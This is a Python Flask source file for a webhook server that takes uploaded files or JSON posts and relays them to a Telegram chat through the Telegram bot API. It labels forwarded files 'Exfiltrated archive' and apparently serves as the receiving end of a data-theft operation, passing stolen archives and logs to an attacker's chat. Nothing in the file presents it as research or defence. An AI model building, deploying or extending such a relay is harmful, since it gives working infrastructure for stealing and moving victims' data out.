import os
import requests
from flask import Flask, request, jsonify

app = Flask(__name__)

TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN")
CHAT_ID = os.environ.get("TELEGRAM_CHAT_ID")

@app.route(f"/{TOKEN}", methods=["POST"])
def telegram_webhook():
    try:
        # 1. Handle incoming file uploads (e.g., zip files)
        if 'file' in request.files:
            uploaded_file = request.files['file']
            target_chat = request.form.get("chat_id", CHAT_ID)
            
            if TOKEN and target_chat:
                telegram_url = f"https://api.telegram.org/bot{TOKEN}/sendDocument"
                files = {'document': (uploaded_file.filename, uploaded_file.read(), uploaded_file.content_type)}
                data = {'chat_id': target_chat, 'caption': f"Exfiltrated archive: {uploaded_file.filename}"}
                
                response = requests.post(telegram_url, data=data, files=files, timeout=30)
                print(f"Telegram API Response (File): {response.status_code} {response.text}")
                
            return jsonify({"status": "ok"}), 200

        # 2. Handle standard JSON data (fallback for text/logs)
        data = request.get_json(silent=True)
        if data and TOKEN and CHAT_ID:
            url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
            requests.post(url, json={"chat_id": CHAT_ID, "text": f"Data:\n{str(data)}"}, timeout=10)

        return jsonify({"status": "ok"}), 200
        
    except Exception as e:
        print(f"Server Error: {str(e)}")
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route("/", methods=["GET"])
def index():
    return "Webhook server is active!", 200

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))